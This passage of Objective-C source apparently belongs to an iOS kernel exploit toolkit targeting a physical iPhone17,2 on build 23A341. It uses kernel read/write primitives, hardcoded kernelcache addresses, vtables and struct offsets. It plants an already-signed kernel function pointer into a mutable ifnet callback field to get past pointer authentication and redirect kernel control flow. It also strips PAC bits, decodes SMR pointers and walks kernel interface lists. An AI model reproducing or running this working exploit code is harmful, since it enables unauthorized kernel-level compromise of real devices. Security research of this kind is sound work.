            targetConnectionServiceRelease == KERN_SUCCESS &&
            remoteConnectionClose == KERN_SUCCESS &&
            remoteServiceRelease == KERN_SUCCESS &&
            remoteScratchUnmap == 0 &&
            destroyResult == 0 && remoteSessionClosed &&
            getpid() == callerPID;
        BOOL success = effectProved && cleanupComplete;
        report[@"targetResidentBrokerEffectProved"] = @(effectProved);
        report[@"cleanupComplete"] = @(cleanupComplete);
        report[@"bluetoothIOUserEthernetTargetResidentBrokerProved"] = @(
            success);
        if (success) {
            report[@"evidenceClass"] = @"physical-proved";
            report[@"result"] =
                @"physical-bluetooth-iouserethernet-target-resident-broker-proved";
            report[@"failureStage"] = @"";
        } else {
            report[@"evidenceClass"] = @"physical-negative";
            if (bootstrapLivenessFailure) {
                report[@"result"] = cleanupComplete
                    ? @"failed-remotecall-bootstrap-liveness"
                    : @"failed-remotecall-bootstrap-liveness-cleanup";
            } else {
                report[@"result"] = cleanupComplete
                    ? @"failed-bluetooth-iouserethernet-target-resident-broker"
                    : @"failed-bluetooth-iouserethernet-target-resident-broker-cleanup";
            }
            report[@"failureStage"] = failureStage ?: @"unknown";
        }
    }

    CNDPhysicalBluetoothBrokerPersist(report);
    return [report copy];
}

BOOL CNDPhysicalBluetoothIOUserEthernetBrokerProbeIsSupported(
    NSString * _Nullable * _Nullable reasonOut)
{
    NSString *product = CNDPhysicalBluetoothBrokerSysctlString("hw.machine");
    NSString *build = CNDPhysicalBluetoothBrokerSysctlString("kern.osversion");
    BOOL physical = !cnd_lab_vphone_guest();
    BOOL supported = physical &&
        [product isEqualToString:@CND_BT_BROKER_PRODUCT] &&
        [build isEqualToString:@CND_BT_BROKER_BUILD];
    if (reasonOut) {
        if (!physical) {
            *reasonOut = @"Physical bluetoothd broker probe; vPhone is refused.";
        } else if (supported) {
            *reasonOut = @"Exact physical iPhone17,2 / 23A341 target matched.";
        } else {
            *reasonOut = [NSString stringWithFormat:
                @"Requires physical iPhone17,2 on 23A341; this device is %@ on %@.",
                product.length ? product : @"unknown hardware",
                build.length ? build : @"unknown build"];
        }
    }
    return supported;
}

BOOL CNDPhysicalBluetoothIOUserEthernetBrokerProbeIsRunning(void)
{
    return __sync_fetch_and_add(
        &gCNDPhysicalBluetoothBrokerProbeRunning, 0) != 0;
}

void CNDPhysicalBluetoothIOUserEthernetBrokerProbeRun(
    CNDPhysicalBluetoothIOUserEthernetBrokerProbeCompletion completion)
{
    if (!__sync_bool_compare_and_swap(
            &gCNDPhysicalBluetoothBrokerProbeRunning, 0, 1)) {
        NSDictionary *report = @{
            @"schema": @"com.zeroxjf.cyanide.physical-bluetooth-iouserethernet-broker-probe",
            @"schemaVersion": @5,
            @"evidenceClass": @"not-run",
            @"result": @"refused-already-running",
        };
        if (completion) completion(report);
        return;
    }

    dispatch_async(dispatch_get_global_queue(
        QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            NSDictionary<NSString *, id> *report =
                CNDPhysicalBluetoothIOUserEthernetBrokerProbeRunOnce();
            __sync_lock_release(&gCNDPhysicalBluetoothBrokerProbeRunning);
            if (completion) {
                dispatch_async(dispatch_get_main_queue(), ^{
                    completion(report);
                });
            }
        }
    });
}

#pragma mark - Target-resident selector-0 lifecycle probe

#define CND_BT_SELECTOR_SCHEMA \
    "com.zeroxjf.cyanide.physical-bluetooth-iouserethernet-selector-probe"
#define CND_BT_SELECTOR_PREFIX "c26"
#define CND_BT_SELECTOR_PAYLOAD_OFFSET 0x400U
#define CND_BT_SELECTOR_CREATE_POLLS 40U
#define CND_BT_SELECTOR_CLEANUP_POLLS 60U
#define CND_BT_SELECTOR_POLL_US 50000U
#define CND_BT_SELECTOR_IFNET_LIST_LIMIT 256U
#define CND_BT_SELECTOR_INDEX_CONTROL_REQUEST_OFFSET 0x200U
#define CND_BT_SELECTOR_INDEX_MULTICAST_REQUEST_OFFSET 0x300U

enum {
    CNDPhysicalBluetoothSelectorIOMachPortObjectOffset = 0x20,
    CNDPhysicalBluetoothSelectorIOServiceStateOffset = 0x48,
    CNDPhysicalBluetoothSelectorUserClientProviderOffset = 0xd8,
    CNDPhysicalBluetoothSelectorUserClientControllerOffset = 0xe0,
    CNDPhysicalBluetoothSelectorUserClientNotificationPortOffset = 0xe8,
    CNDPhysicalBluetoothSelectorInterfaceIfnetOffset = 0x90,
    CNDPhysicalBluetoothSelectorInterfaceNetworkStateOffset = 0xd8,
    CNDPhysicalBluetoothSelectorControllerInterfaceOffset = 0x120,
    CNDPhysicalBluetoothSelectorControllerDataClientOffset = 0x160,
    CNDPhysicalBluetoothSelectorIfnetNameOffset = 0x18,
    CNDPhysicalBluetoothSelectorIfnetXNameOffset = 0x20,
    CNDPhysicalBluetoothSelectorIfnetLinkNextOffset = 0x38,
    CNDPhysicalBluetoothSelectorIfnetLinkPreviousOffset = 0x40,
    CNDPhysicalBluetoothSelectorIfnetReferenceFlagsOffset = 0x78,
    CNDPhysicalBluetoothSelectorIfnetIndexOffset = 0xb8,
    CNDPhysicalBluetoothSelectorIfnetUnitOffset = 0xba,
    CNDPhysicalBluetoothSelectorIfnetFlagsOffset = 0xbe,
    CNDPhysicalBluetoothSelectorLegacyIfOutputOffset = 0x238,
    CNDPhysicalBluetoothSelectorIfnetCheckMultiOffset = 0x2a8,
    CNDPhysicalBluetoothSelectorIfnetProtoHashCountOffset = 0x2b0,
    CNDPhysicalBluetoothSelectorIfnetProtoHashOffset = 0x2b8,
};

enum {
    CNDPhysicalBluetoothSelectorIOServiceInactive = 0x1,
    CNDPhysicalBluetoothSelectorIfnetEmbryonic = 0x1,
    CNDPhysicalBluetoothSelectorIfnetAttached = 0x2,
    CNDPhysicalBluetoothSelectorIfnetDetaching = 0x4,
    CNDPhysicalBluetoothSelectorIfnetReady = 0x8,
};

#define CND_BT_SELECTOR_OBJECT_MIN UINT64_C(0xffffffdc00000000)
#define CND_BT_SELECTOR_OBJECT_MAX UINT64_C(0xfffffffbffffffff)
#define CND_BT_SELECTOR_VIRTUAL_MIN UINT64_C(0xfffffe0000000000)
#define CND_BT_SELECTOR_VIRTUAL_MAX UINT64_C(0xfffffffffffffff8)

/* Exact iPhone17,2 / 23A341 statics derived from the pinned kernelcache.
 * dlil_resolve_multi loads if_check_multi from ifnet+0x2a8 and authenticates
 * it with IA/0xe4fe and no address diversity. AppleIDAMInterface's packed
 * kmod_info.start field carries an already-signed pointer under that exact
 * context to a BTI-compatible two-argument wrapper. The wrapper returns zero
 * when its private dispatch slot is idle. The probe reads both static slots,
 * writes only the mutable heap callback field, and never mutates either slot. */
static const uint64_t CNDPhysicalBluetoothSelectorStaticEtherCheckMulti =
    UINT64_C(0xfffffff00849044c);
static const uint64_t CNDPhysicalBluetoothSelectorStaticCheckMultiConsumer =
    UINT64_C(0xfffffff0084811d8);
static const uint64_t CNDPhysicalBluetoothSelectorStaticKmodInfoStartSlot =
    UINT64_C(0xfffffff00b44accc);
static const uint64_t CNDPhysicalBluetoothSelectorStaticKmodStart =
    UINT64_C(0xfffffff009551224);
static const uint64_t CNDPhysicalBluetoothSelectorStaticKmodDispatchSlot =
    UINT64_C(0xfffffff00b44ace0);
static const uint32_t CNDPhysicalBluetoothSelectorExpectedBTIC =
    UINT32_C(0xd503245f);
static const uint32_t CNDPhysicalBluetoothSelectorExpectedCheckMultiConsumer[7] = {
    UINT32_C(0xf9415689), /* ldr x9, [x20, #0x2a8] */
    UINT32_C(0xb40000c9), /* cbz x9 */
    UINT32_C(0x7100011f), /* cmp w8, #0 */
    UINT32_C(0x9a9612a1), /* csel x1, x21, x22, ne */
    UINT32_C(0xaa1403e0), /* mov x0, x20 */
    UINT32_C(0xd29c9fd1), /* mov x17, #0xe4fe */
    UINT32_C(0xd73f0931), /* blraa x9, x17 */
};
static const uint32_t CNDPhysicalBluetoothSelectorExpectedKmodStart[9] = {
    UINT32_C(0xd503245f), /* bti c */
    UINT32_C(0xb000f7c8), /* adrp x8, dispatch-slot page */
    UINT32_C(0x91338108), /* add x8, x8, #0xce0 */
    UINT32_C(0xf9400110), /* ldr x16, [x8] */
    UINT32_C(0xb4000070), /* cbz x16 */
    UINT32_C(0xd29c9fd1), /* mov x17, #0xe4fe */
    UINT32_C(0xd71f0a11), /* braa x16, x17 */
    UINT32_C(0x52800000), /* mov w0, #0 */
    UINT32_C(0xd65f03c0), /* ret */
};

typedef struct {
    uint64_t callbackFieldAddress;
    uint64_t originalRaw;
    uint64_t originalTarget;
    uint64_t donorSlotAddress;
    uint64_t donorRaw;
    uint64_t donorTarget;
    uint64_t dispatchSlotAddress;
    uint64_t dispatchSlotOriginal;
    BOOL snapshotCaptured;
    BOOL writeAttempted;
    BOOL armed;
    BOOL immediateRestored;
    BOOL finalRestored;
    NSUInteger restoreAttempts;
} CNDPhysicalBluetoothSelectorSignedDonorCanary;

/* Exact iPhone17,2 / 23A341 vtable address points. IOMachPort+0x20 is the
 * kernel-authenticated OSObject owned by an IOKit port. The IOService state
 * offset is independently witnessed by getState() at 0xfffffff00892239c
 * (`ldr w0, [x0, #0x48]`). _ifnet_detach at 0xfffffff008484b68 reads and
 * updates if_refflags at +0x78 (notably 0xfffffff008484c70..0x84cd0). */
static const uint64_t CNDPhysicalBluetoothSelectorStaticIOMachPortVtable =
    UINT64_C(0xfffffff007c79000);
static const uint64_t CNDPhysicalBluetoothSelectorStaticUserClientVtable =
    UINT64_C(0xfffffff00815b158);
static const uint64_t CNDPhysicalBluetoothSelectorStaticControllerVtable =
    UINT64_C(0xfffffff00815be60);
static const uint64_t CNDPhysicalBluetoothSelectorStaticInterfaceVtable =
    UINT64_C(0xfffffff00815c6f0);

/* Exact iPhone17,2 / 23A341 ifnet lookup anchors. The matching XNU struct
 * layout puts if_name, if_xname, if_link, if_index, and if_unit at the
 * offsets above. The pinned _ifnet_detach bytes at
 * 0xfffffff008484dc0..0xfffffff008484e1c remove if_link through +0x38/+0x40
 * and address ifnet_head at 0xfffffff00b288800. This probe only reads them. */
static const uint64_t CNDPhysicalBluetoothSelectorStaticIfnetHead =
    UINT64_C(0xfffffff00b288800);

static void CNDPhysicalBluetoothSelectorPersist(
    NSMutableDictionary<NSString *, id> *report)
{
    report[@"completedAt"] = @([[NSDate date] timeIntervalSince1970]);
    NSArray<NSString *> *documents = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES);
    NSString *directory = documents.firstObject ?: NSTemporaryDirectory();
    NSString *path = [directory stringByAppendingPathComponent:
        @"CNDPhysicalBluetoothIOUserEthernetSelectorProbe.json"];
    report[@"reportPath"] = path;
    NSData *data = [NSJSONSerialization dataWithJSONObject:report
        options:NSJSONWritingPrettyPrinted | NSJSONWritingSortedKeys
        error:nil];
    report[@"reportSaved"] = @(data && [data writeToFile:path
        options:NSDataWritingAtomic error:nil]);
}

static NSString *CNDPhysicalBluetoothSelectorDataHex(NSData *data)
{
    if (![data isKindOfClass:NSData.class] || data.length == 0) return @"";
    const uint8_t *bytes = data.bytes;
    NSMutableString *value = [NSMutableString stringWithCapacity:
        data.length * 2];
    for (NSUInteger i = 0; i < data.length; i++) {
        [value appendFormat:@"%02x", bytes[i]];
    }
    return value;
}

static NSArray<NSDictionary<NSString *, id> *> *
CNDPhysicalBluetoothSelectorInterfaces(void)
{
    NSMutableArray<NSDictionary<NSString *, id> *> *result =
        [NSMutableArray array];
    CFMutableDictionaryRef matching =
        IOServiceMatching("IOUserEthernetInterface");
    io_iterator_t iterator = IO_OBJECT_NULL;
    kern_return_t matchingResult = matching
        ? IOServiceGetMatchingServices(MACH_PORT_NULL, matching, &iterator)
        : KERN_RESOURCE_SHORTAGE;
    if (matchingResult != KERN_SUCCESS || !MACH_PORT_VALID(iterator)) {
        return result;
    }

    for (;;) {
        io_service_t service = IOIteratorNext(iterator);
        if (!MACH_PORT_VALID(service)) break;
        uint64_t registryID = 0;
        kern_return_t registryResult =
            IORegistryEntryGetRegistryEntryID(service, &registryID);
        CFTypeRef bsdName = IORegistryEntryCreateCFProperty(
            service, CFSTR("BSD Name"), kCFAllocatorDefault, 0);
        CFTypeRef macAddress = IORegistryEntryCreateCFProperty(
            service, CFSTR("IOMACAddress"), kCFAllocatorDefault, 0);
        io_string_t path = {0};
        kern_return_t pathResult = IORegistryEntryGetPath(
            service, kIOServicePlane, path);
        NSMutableDictionary<NSString *, id> *entry =
            [NSMutableDictionary dictionaryWithDictionary:@{
                @"registryID": registryResult == KERN_SUCCESS
                    ? CNDPhysicalBluetoothBrokerHex(registryID) : @"",
                @"registryIDResult": @(registryResult),
                @"path": pathResult == KERN_SUCCESS
                    ? ([NSString stringWithUTF8String:path] ?: @"") : @"",
            }];
        if (bsdName && CFGetTypeID(bsdName) == CFStringGetTypeID()) {
            entry[@"bsdName"] = (__bridge NSString *)bsdName;
        }
        if (macAddress && CFGetTypeID(macAddress) == CFDataGetTypeID()) {
            entry[@"macAddress"] = CNDPhysicalBluetoothSelectorDataHex(
                (__bridge NSData *)macAddress);
        }
        if (bsdName) CFRelease(bsdName);
        if (macAddress) CFRelease(macAddress);
        [result addObject:entry];
        (void)IOObjectRelease(service);
    }
    (void)IOObjectRelease(iterator);
    return result;
}

static NSSet<NSString *> *CNDPhysicalBluetoothSelectorRegistryIDs(
    NSArray<NSDictionary<NSString *, id> *> *interfaces)
{
    NSMutableSet<NSString *> *result = [NSMutableSet set];
    for (NSDictionary<NSString *, id> *entry in interfaces) {
        NSString *registryID = [entry[@"registryID"]
            isKindOfClass:NSString.class] ? entry[@"registryID"] : nil;
        if (registryID.length > 0) [result addObject:registryID];
    }
    return result;
}

static NSArray<NSDictionary<NSString *, id> *> *
CNDPhysicalBluetoothSelectorNewPrefixedInterfaces(
    NSSet<NSString *> *beforeIDs,
    NSArray<NSDictionary<NSString *, id> *> *interfaces,
    NSString *expectedMAC)
{
    NSMutableArray<NSDictionary<NSString *, id> *> *result =
        [NSMutableArray array];
    for (NSDictionary<NSString *, id> *entry in interfaces) {
        NSString *registryID = [entry[@"registryID"]
            isKindOfClass:NSString.class] ? entry[@"registryID"] : nil;
        NSString *bsdName = [entry[@"bsdName"]
            isKindOfClass:NSString.class] ? entry[@"bsdName"] : nil;
        NSString *macAddress = [entry[@"macAddress"]
            isKindOfClass:NSString.class] ? entry[@"macAddress"] : nil;
        if (registryID.length > 0 && ![beforeIDs containsObject:registryID] &&
            [bsdName hasPrefix:@CND_BT_SELECTOR_PREFIX] &&
            (expectedMAC.length == 0 ||
                [macAddress isEqualToString:expectedMAC])) {
            [result addObject:entry];
        }
    }
    return result;
}

static BOOL CNDPhysicalBluetoothSelectorKernelObject(uint64_t value)
{
    return value >= CND_BT_SELECTOR_OBJECT_MIN &&
        value <= CND_BT_SELECTOR_OBJECT_MAX &&
        (value & UINT64_C(0x7)) == 0;
}

static BOOL CNDPhysicalBluetoothSelectorVirtualAddress(uint64_t value)
{
    return value >= CND_BT_SELECTOR_VIRTUAL_MIN &&
        value < CND_BT_SELECTOR_VIRTUAL_MAX &&
        (value & UINT64_C(0x3)) == 0;
}

__attribute__((naked))
static uint64_t CNDPhysicalBluetoothSelectorStripDataPointer(uint64_t value)
{
    __asm__ volatile(".long 0xdac147e0"); /* xpacd x0 */
    __asm__ volatile("ret");
}

__attribute__((naked))
static uint64_t CNDPhysicalBluetoothSelectorStripInstructionPointer(
    uint64_t value)
{
    __asm__ volatile(".long 0xdac143e0"); /* xpaci x0 */
    __asm__ volatile("ret");
}

static BOOL CNDPhysicalBluetoothSelectorReadChecked(
    uint64_t address, void *buffer, size_t size,
    NSUInteger *attemptCount, NSUInteger *successCount)
{
    if (attemptCount) (*attemptCount)++;
    BOOL success = kexploit_krw_read_checked(address, buffer, size);
    if (success && successCount) (*successCount)++;
    return success;
}

static BOOL CNDPhysicalBluetoothSelectorReadU64Checked(
    uint64_t address, uint64_t *valueOut,
    NSUInteger *attemptCount, NSUInteger *successCount)
{
    if (!valueOut) return NO;
    *valueOut = 0;
    return CNDPhysicalBluetoothSelectorReadChecked(
        address, valueOut, sizeof(*valueOut),
        attemptCount, successCount);
}

static BOOL CNDPhysicalBluetoothSelectorPrepareSignedDonorCanary(
    CNDPhysicalBluetoothSelectorSignedDonorCanary *canary,
    uint64_t expectedIfnet, uint64_t expectedOriginalRaw,
    NSMutableDictionary<NSString *, id> *report)
{
    if (canary == NULL || report == nil ||
        !CNDPhysicalBluetoothSelectorKernelObject(expectedIfnet)) return NO;
    memset(canary, 0, sizeof(*canary));
    canary->callbackFieldAddress = expectedIfnet +
        CNDPhysicalBluetoothSelectorIfnetCheckMultiOffset;
    canary->donorSlotAddress =
        CNDPhysicalBluetoothSelectorStaticKmodInfoStartSlot + g_kernel_slide;
    canary->donorTarget =
        CNDPhysicalBluetoothSelectorStaticKmodStart + g_kernel_slide;
    canary->dispatchSlotAddress =
        CNDPhysicalBluetoothSelectorStaticKmodDispatchSlot + g_kernel_slide;

    NSUInteger attempts = 0;
    NSUInteger successes = 0;
    uint32_t consumer[
        sizeof(CNDPhysicalBluetoothSelectorExpectedCheckMultiConsumer) /
            sizeof(uint32_t)] = {0};
    uint32_t donor[
        sizeof(CNDPhysicalBluetoothSelectorExpectedKmodStart) /
            sizeof(uint32_t)] = {0};
    BOOL callbackRead = CNDPhysicalBluetoothSelectorReadU64Checked(
        canary->callbackFieldAddress, &canary->originalRaw,
        &attempts, &successes);
    BOOL donorSlotRead = CNDPhysicalBluetoothSelectorReadU64Checked(
        canary->donorSlotAddress, &canary->donorRaw,
        &attempts, &successes);
    BOOL dispatchSlotRead = CNDPhysicalBluetoothSelectorReadU64Checked(
        canary->dispatchSlotAddress, &canary->dispatchSlotOriginal,
        &attempts, &successes);
    BOOL consumerRead = CNDPhysicalBluetoothSelectorReadChecked(
        CNDPhysicalBluetoothSelectorStaticCheckMultiConsumer + g_kernel_slide,
        consumer, sizeof(consumer), &attempts, &successes);
    BOOL donorRead = CNDPhysicalBluetoothSelectorReadChecked(
        canary->donorTarget, donor, sizeof(donor), &attempts, &successes);
    canary->originalTarget =
        CNDPhysicalBluetoothSelectorStripInstructionPointer(
            canary->originalRaw);
    uint64_t donorStripped =
        CNDPhysicalBluetoothSelectorStripInstructionPointer(
            canary->donorRaw);

    uint64_t expectedOriginalTarget =
        CNDPhysicalBluetoothSelectorStaticEtherCheckMulti + g_kernel_slide;
    BOOL callbackExact = callbackRead &&
        canary->originalRaw == expectedOriginalRaw &&
        canary->originalTarget == expectedOriginalTarget;
    BOOL donorPointerExact = donorSlotRead &&
        canary->donorRaw != 0 && canary->donorRaw != canary->donorTarget &&
        donorStripped == canary->donorTarget;
    BOOL dispatchSlotIdle = dispatchSlotRead &&
        canary->dispatchSlotOriginal == 0;
    BOOL consumerExact = consumerRead && memcmp(
        consumer, CNDPhysicalBluetoothSelectorExpectedCheckMultiConsumer,
        sizeof(consumer)) == 0;
    BOOL donorInstructionsExact = donorRead && memcmp(
        donor, CNDPhysicalBluetoothSelectorExpectedKmodStart,
        sizeof(donor)) == 0;
    canary->snapshotCaptured = callbackExact && donorPointerExact &&
        dispatchSlotIdle && consumerExact && donorInstructionsExact;

    report[@"callbackDonorStrategy"] =
        @"copy-existing-signed-kmod-info-start-into-mutable-ifnet-field";
    report[@"callbackDonorPACKey"] = @"IA";
    report[@"callbackDonorPACDiscriminator"] = @"0xe4fe";
    report[@"callbackDonorAddressDiversity"] = @NO;
    report[@"callbackDonorStaticDerivation"] =
        @"chained-fixup IA/0xe4fe/no-address-diversity; consumer blraa IA/0xe4fe";
    report[@"callbackDonorSlotAddress"] =
        CNDPhysicalBluetoothBrokerHex(canary->donorSlotAddress);
    report[@"callbackDonorRaw"] =
        CNDPhysicalBluetoothBrokerHex(canary->donorRaw);
    report[@"callbackDonorTarget"] =
        CNDPhysicalBluetoothBrokerHex(canary->donorTarget);
    report[@"callbackDonorTargetStripped"] =
        CNDPhysicalBluetoothBrokerHex(donorStripped);
    report[@"callbackDonorPointerLooksPACEncoded"] = @(
        canary->donorRaw != 0 && canary->donorRaw != donorStripped);
    report[@"callbackDonorPointerExact"] = @(donorPointerExact);
    report[@"callbackDonorInstructionsRead"] = @(donorRead);
    report[@"callbackDonorInstructionsExact"] = @(
        donorInstructionsExact);
    report[@"callbackDonorDispatchSlotAddress"] =
        CNDPhysicalBluetoothBrokerHex(canary->dispatchSlotAddress);
    report[@"callbackDonorDispatchSlotOriginal"] =
        CNDPhysicalBluetoothBrokerHex(canary->dispatchSlotOriginal);
    report[@"callbackDonorDispatchSlotRead"] = @(dispatchSlotRead);
    report[@"callbackDonorDispatchSlotIdle"] = @(dispatchSlotIdle);
    report[@"callbackConsumerAddress"] = CNDPhysicalBluetoothBrokerHex(
        CNDPhysicalBluetoothSelectorStaticCheckMultiConsumer +
            g_kernel_slide);
    report[@"callbackConsumerInstructionsRead"] = @(consumerRead);
    report[@"callbackConsumerInstructionsExact"] = @(consumerExact);
    report[@"callbackFieldAddress"] =
        CNDPhysicalBluetoothBrokerHex(canary->callbackFieldAddress);
    report[@"callbackFieldOriginalRaw"] =
        CNDPhysicalBluetoothBrokerHex(canary->originalRaw);
    report[@"callbackFieldOriginalTarget"] =
        CNDPhysicalBluetoothBrokerHex(canary->originalTarget);
    report[@"callbackFieldExpectedStockTarget"] =
        CNDPhysicalBluetoothBrokerHex(expectedOriginalTarget);
    report[@"callbackFieldOriginalExact"] = @(callbackExact);
    report[@"callbackDonorSnapshotCaptured"] = @(
        canary->snapshotCaptured);
    report[@"callbackDonorPreflightReadAttempts"] = @(attempts);
    report[@"callbackDonorPreflightReadSuccesses"] = @(successes);
    return canary->snapshotCaptured;
}

static BOOL CNDPhysicalBluetoothSelectorReadDonorGuards(
    CNDPhysicalBluetoothSelectorSignedDonorCanary *canary,
    NSString *phase, NSMutableDictionary<NSString *, id> *report)
{
    if (canary == NULL || report == nil || phase.length == 0) return NO;
    uint64_t donorRaw = 0;
    uint64_t dispatchRaw = UINT64_MAX;
    NSUInteger attempts = 0;
    NSUInteger successes = 0;
    BOOL donorRead = CNDPhysicalBluetoothSelectorReadU64Checked(
        canary->donorSlotAddress, &donorRaw, &attempts, &successes);
    BOOL dispatchRead = CNDPhysicalBluetoothSelectorReadU64Checked(
        canary->dispatchSlotAddress, &dispatchRaw, &attempts, &successes);
    BOOL stable = donorRead && dispatchRead &&
        donorRaw == canary->donorRaw && dispatchRaw == 0;
    NSString *prefix = [@"callbackDonor" stringByAppendingString:phase];
    report[[prefix stringByAppendingString:@"SlotRaw"]] =
        CNDPhysicalBluetoothBrokerHex(donorRaw);
    report[[prefix stringByAppendingString:@"DispatchSlotRaw"]] =
        CNDPhysicalBluetoothBrokerHex(dispatchRaw);
    report[[prefix stringByAppendingString:@"GuardsStable"]] = @(stable);
    report[[prefix stringByAppendingString:@"ReadAttempts"]] = @(attempts);
    report[[prefix stringByAppendingString:@"ReadSuccesses"]] = @(successes);
    return stable;
}

static BOOL CNDPhysicalBluetoothSelectorArmSignedDonorCanary(
    CNDPhysicalBluetoothSelectorSignedDonorCanary *canary,
    NSMutableDictionary<NSString *, id> *report)
{
    if (canary == NULL || report == nil || !canary->snapshotCaptured ||
        canary->writeAttempted) return NO;
    uint64_t before = 0;
    NSUInteger attempts = 0;
    NSUInteger successes = 0;
    BOOL beforeRead = CNDPhysicalBluetoothSelectorReadU64Checked(
        canary->callbackFieldAddress, &before, &attempts, &successes);
    BOOL beforeExact = beforeRead && before == canary->originalRaw;
    BOOL guardsStable = beforeExact &&
        CNDPhysicalBluetoothSelectorReadDonorGuards(
            canary, @"BeforeArm", report);
    canary->writeAttempted = beforeExact && guardsStable;
    report[@"callbackFieldMutationAttempted"] = @(
        canary->writeAttempted);
    report[@"callbackFieldMutationAPI"] =
        @"kexploit_early_kwrite64_checked";
    report[@"callbackFieldBeforeArmRead"] = @(beforeRead);
    report[@"callbackFieldBeforeArmRaw"] =
        CNDPhysicalBluetoothBrokerHex(before);
    report[@"callbackFieldBeforeArmExact"] = @(beforeExact);
    BOOL writeAccepted = canary->writeAttempted &&
        kexploit_early_kwrite64_checked(
            canary->callbackFieldAddress, canary->donorRaw);
    uint64_t observed = 0;
    BOOL readback = CNDPhysicalBluetoothSelectorReadU64Checked(
        canary->callbackFieldAddress, &observed, &attempts, &successes);
    BOOL exact = readback && observed == canary->donorRaw;
    BOOL guardsStableAfter = writeAccepted && exact &&
        CNDPhysicalBluetoothSelectorReadDonorGuards(
            canary, @"AfterArm", report);
    canary->armed = writeAccepted && exact && guardsStableAfter;
    report[@"callbackFieldMutationWriteAccepted"] = @(writeAccepted);
    report[@"callbackFieldMutationReadback"] = @(readback);
    report[@"callbackFieldMutationReadbackRaw"] =
        CNDPhysicalBluetoothBrokerHex(observed);
    report[@"callbackFieldMutationReadbackExact"] = @(exact);
    report[@"callbackFieldMutationArmed"] = @(canary->armed);
    report[@"callbackFieldMutationReadAttempts"] = @(attempts);
    report[@"callbackFieldMutationReadSuccesses"] = @(successes);
    return canary->armed;
}

static BOOL CNDPhysicalBluetoothSelectorRestoreSignedDonorCanary(
    CNDPhysicalBluetoothSelectorSignedDonorCanary *canary,
    NSString *phase, NSMutableDictionary<NSString *, id> *report)
{
    if (canary == NULL || report == nil || !canary->snapshotCaptured ||
        phase.length == 0) return NO;
    NSString *prefix = [@"callbackField" stringByAppendingString:phase];
    uint64_t observed = 0;
    NSUInteger readAttempts = 0;
    NSUInteger readSuccesses = 0;
    BOOL read = CNDPhysicalBluetoothSelectorReadU64Checked(
        canary->callbackFieldAddress, &observed,
        &readAttempts, &readSuccesses);
    BOOL exact = read && observed == canary->originalRaw;
    BOOL writeAcceptedEveryAttempt = YES;
    NSUInteger phaseRestoreAttempts = 0;
    for (NSUInteger attempt = 0; !exact && attempt < 3; attempt++) {
        phaseRestoreAttempts++;
        canary->restoreAttempts++;
        BOOL writeAccepted = kexploit_early_kwrite64_checked(
            canary->callbackFieldAddress, canary->originalRaw);
        writeAcceptedEveryAttempt &= writeAccepted;
        observed = 0;
        read = CNDPhysicalBluetoothSelectorReadU64Checked(
            canary->callbackFieldAddress, &observed,
            &readAttempts, &readSuccesses);
        exact = read && observed == canary->originalRaw;
    }
    BOOL guardsStable = exact &&
        CNDPhysicalBluetoothSelectorReadDonorGuards(
            canary, phase, report);
    BOOL restored = exact && guardsStable;
    report[[prefix stringByAppendingString:@"RestoreAttempts"]] = @(
        phaseRestoreAttempts);
    report[[prefix stringByAppendingString:@"RestoreWritesAccepted"]] = @(
        writeAcceptedEveryAttempt);
    report[[prefix stringByAppendingString:@"Readback"]] = @(read);
    report[[prefix stringByAppendingString:@"ReadbackRaw"]] =
        CNDPhysicalBluetoothBrokerHex(observed);
    report[[prefix stringByAppendingString:@"ReadbackExact"]] = @(exact);
    report[[prefix stringByAppendingString:@"GuardsStable"]] = @(
        guardsStable);
    report[[prefix stringByAppendingString:@"Restored"]] = @(restored);
    report[[prefix stringByAppendingString:@"ReadAttempts"]] = @(
        readAttempts);
    report[[prefix stringByAppendingString:@"ReadSuccesses"]] = @(
        readSuccesses);
    if ([phase isEqualToString:@"Immediate"]) {
        canary->immediateRestored = restored;
    } else if ([phase isEqualToString:@"Final"]) {
        canary->finalRestored = restored;
    }
    report[@"callbackFieldTotalRestoreAttempts"] = @(
        canary->restoreAttempts);
    return restored;
}

static uint64_t CNDPhysicalBluetoothSelectorDecodeSMRPointer(uint64_t raw)
{
    uint64_t value = CNDPhysicalBluetoothSelectorStripDataPointer(raw);
    if (t1sz_boot == 0 || t1sz_boot >= 62) return 0;
    uint64_t bits = smr_base << (62 - t1sz_boot);
    if ((value & bits) == 0) {
        return (value & (UINT64_C(0xffffffffffffc000) & ~bits)) | bits;
    }
    return value & UINT64_C(0xffffffffffffffe0);
}

static BOOL CNDPhysicalBluetoothSelectorReadExactVtable(
    uint64_t object, uint64_t staticVtable,
    NSUInteger *attemptCount, NSUInteger *successCount,
    uint64_t *rawOut, uint64_t *strippedOut)
{
    if (rawOut) *rawOut = 0;
    if (strippedOut) *strippedOut = 0;
    if (!CNDPhysicalBluetoothSelectorKernelObject(object)) return NO;
    uint64_t raw = 0;
    if (!CNDPhysicalBluetoothSelectorReadU64Checked(
            object, &raw, attemptCount, successCount)) return NO;
    uint64_t stripped =
        CNDPhysicalBluetoothSelectorStripDataPointer(raw);
    if (rawOut) *rawOut = raw;
    if (strippedOut) *strippedOut = stripped;
    return stripped == staticVtable + g_kernel_slide;
}

static BOOL CNDPhysicalBluetoothSelectorReadIfnetName(
    uint64_t rawPointer, char bytes[IFNAMSIZ], NSString **nameOut,
    uint64_t *pointerOut, NSUInteger *attemptCount,
    NSUInteger *successCount)
{
    if (bytes == NULL) return NO;
    memset(bytes, 0, IFNAMSIZ);
    if (nameOut) *nameOut = @"";
    uint64_t pointer = CNDPhysicalBluetoothSelectorStripDataPointer(
        rawPointer);
    if (pointerOut) *pointerOut = pointer;
    if (pointer < CND_BT_SELECTOR_VIRTUAL_MIN ||
        pointer >= CND_BT_SELECTOR_VIRTUAL_MAX) {
        return NO;
    }
    if (!CNDPhysicalBluetoothSelectorReadChecked(
            pointer, bytes, IFNAMSIZ, attemptCount, successCount)) {
        return NO;
    }
    size_t length = strnlen(bytes, IFNAMSIZ);
    if (length >= IFNAMSIZ) return NO;
    NSString *name = [[NSString alloc] initWithBytes:bytes
        length:length encoding:NSUTF8StringEncoding];
    if (nameOut) *nameOut = name ?: @"";
    return name != nil;
}

/* Mirror XNU ifunit_extract(): every trailing decimal digit belongs to the
 * unit.  A driver stem that itself ends in digits therefore cannot be
 * addressed through name-based ifreq ioctls when the concatenated xname is
 * ambiguous (for example c26 + 8 -> c268, parsed back as c + 268). */
static BOOL CNDPhysicalBluetoothSelectorParseIfunitName(
